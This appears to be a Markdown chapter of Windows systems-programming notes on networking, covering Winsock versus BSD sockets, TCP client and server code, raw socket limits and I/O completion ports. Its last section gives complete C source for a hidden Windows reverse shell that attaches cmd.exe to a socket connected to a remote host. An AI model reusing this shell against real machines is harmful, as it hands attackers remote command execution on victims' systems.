# Networking

## Winsock vs Berkeley Sockets

Winsock (Windows Sockets) is the Windows networking API. It's derived from
BSD sockets but with significant differences:

| Aspect | BSD Sockets | Winsock |
|--------|-------------|---------|
| Header | `<sys/socket.h>` | `<winsock2.h>`, `<ws2tcpip.h>` |
| Init | None | `WSAStartup()` required |
| Socket type | `int` | `SOCKET` (unsigned) |
| Error | `errno` | `WSAGetLastError()` |
| Invalid socket | `-1` | `INVALID_SOCKET` |
| Close | `close(fd)` | `closesocket(s)` |
| Non-blocking | `fcntl(O_NONBLOCK)` | `ioctlsocket(FIONBIO)` |
| Link | `-lsocket` | `ws2_32.lib` |

Critical: sockets are NOT file descriptors on Windows. You cannot use
`ReadFile`/`WriteFile` on sockets (unless using overlapped I/O with
`WSASocket` + `WSA_FLAG_OVERLAPPED`). Use `send`/`recv` or `WSASend`/`WSARecv`.

## Winsock2 API Usage

```c
#include <winsock2.h>
#include <ws2tcpip.h>
#pragma comment(lib, "ws2_32.lib")

// Initialize Winsock
WSADATA wsa;
WSAStartup(MAKEWORD(2, 2), &wsa);

// TCP client
SOCKET s = socket(AF_INET, SOCK_STREAM, IPPROTO_TCP);

struct sockaddr_in addr;
addr.sin_family = AF_INET;
addr.sin_port = htons(4444);
inet_pton(AF_INET, "10.0.0.1", &addr.sin_addr);

connect(s, (struct sockaddr*)&addr, sizeof(addr));

char buf[1024];
int n = recv(s, buf, sizeof(buf), 0);
send(s, "OK", 2, 0);

closesocket(s);
WSACleanup();
```

TCP server:
```c
SOCKET srv = socket(AF_INET, SOCK_STREAM, 0);
struct sockaddr_in local = { AF_INET, htons(8080), { INADDR_ANY } };
bind(srv, (struct sockaddr*)&local, sizeof(local));
listen(srv, SOMAXCONN);

SOCKET client = accept(srv, NULL, NULL);
// handle client
closesocket(client);
closesocket(srv);
```

## Raw Sockets

On Windows, raw socket support is restricted:

- `SOCK_RAW` with `IPPROTO_TCP`/`IPPROTO_UDP` can receive but not send forged
  packets (since XP SP2). Outbound raw TCP/UDP is blocked.
- `IPPROTO_ICMP` raw sockets work (used by `ping`).
- `IP_HDRINCL` allows crafting IP headers for ICMP but not TCP/UDP.
- Full raw socket access requires: admin privileges, specific protocol, and
  Windows Firewall configuration.

For packet crafting on Windows, alternatives:
- **WinPcap/Npcap**: raw frame injection at layer 2
- **WFP (Windows Filtering Platform)**: kernel-mode packet interception
- **NDIS filter drivers**: deepest level of network stack access

## I/O Completion Ports (IOCP)

IOCP is the Windows equivalent of `epoll`/`kqueue` -- the scalable async I/O
multiplexing mechanism. It's used by every high-performance Windows server.

Architecture:
```
                              +-----------+
  Completed I/O  ----------> | IOCP      | ------> Worker threads
  (from kernel)               | (queue)   |        (GetQueuedCompletionStatus)
                              +-----------+
```

The kernel queues completion packets when overlapped I/O finishes. Worker
threads dequeue and process them. IOCP automatically limits concurrency
to the number of CPUs (configurable).

```c
// 1. Create IOCP
HANDLE hIOCP = CreateIoCompletionPort(INVALID_HANDLE_VALUE,
    NULL, 0, 0);  // 0 = numConcurrent = #CPUs

// 2. Associate socket with IOCP
SOCKET s = WSASocket(AF_INET, SOCK_STREAM, 0, NULL, 0, WSA_FLAG_OVERLAPPED);
CreateIoCompletionPort((HANDLE)s, hIOCP, (ULONG_PTR)s, 0);
// CompletionKey = s (used to identify which socket completed)

// 3. Start overlapped recv
typedef struct {
    OVERLAPPED ov;
    WSABUF     wbuf;
    char       buffer[4096];
} IO_CONTEXT;

IO_CONTEXT* ctx = calloc(1, sizeof(IO_CONTEXT));
ctx->wbuf.buf = ctx->buffer;
ctx->wbuf.len = sizeof(ctx->buffer);

DWORD flags = 0;
WSARecv(s, &ctx->wbuf, 1, NULL, &flags, &ctx->ov, NULL);

// 4. Worker thread loop
DWORD transferred;
ULONG_PTR key;
LPOVERLAPPED pOv;
while (GetQueuedCompletionStatus(hIOCP, &transferred, &key, &pOv, INFINITE)) {
    IO_CONTEXT* ctx = CONTAINING_RECORD(pOv, IO_CONTEXT, ov);
    SOCKET sock = (SOCKET)key;

    if (transferred == 0) {
        closesocket(sock);
        free(ctx);
        continue;
    }

    // Process ctx->buffer[0..transferred-1]
    // Repost recv for more data
    DWORD flags = 0;
    ctx->wbuf.len = sizeof(ctx->buffer);
    WSARecv(sock, &ctx->wbuf, 1, NULL, &flags, &ctx->ov, NULL);
}
```

IOCP scales to 10,000+ concurrent connections with a small thread pool.
The key insight: threads are not blocked on individual sockets -- they process
whichever socket has data ready.

## Practical: Reverse Shell

```c
#include <winsock2.h>
#pragma comment(lib, "ws2_32.lib")

void ReverseShell(const char* host, USHORT port) {
    WSADATA wsa;
    WSAStartup(MAKEWORD(2,2), &wsa);

    SOCKET s = WSASocketW(AF_INET, SOCK_STREAM, 0, NULL, 0, 0);
    struct sockaddr_in addr = { AF_INET, htons(port) };
    inet_pton(AF_INET, host, &addr.sin_addr);
    WSAConnect(s, (struct sockaddr*)&addr, sizeof(addr), NULL, NULL, NULL, NULL);

    STARTUPINFOW si = { sizeof(si) };
    si.dwFlags = STARTF_USESTDHANDLES;
    si.hStdInput = si.hStdOutput = si.hStdError = (HANDLE)s;
    PROCESS_INFORMATION pi;
    CreateProcessW(L"C:\\Windows\\System32\\cmd.exe", NULL, NULL, NULL,
        TRUE, CREATE_NO_WINDOW, NULL, NULL, &si, &pi);

    WaitForSingleObject(pi.hProcess, INFINITE);
    closesocket(s);
    WSACleanup();
}
```

This works because on Windows, socket handles can be used as stdin/stdout/stderr
handles when inherited by child processes via `STARTF_USESTDHANDLES`.
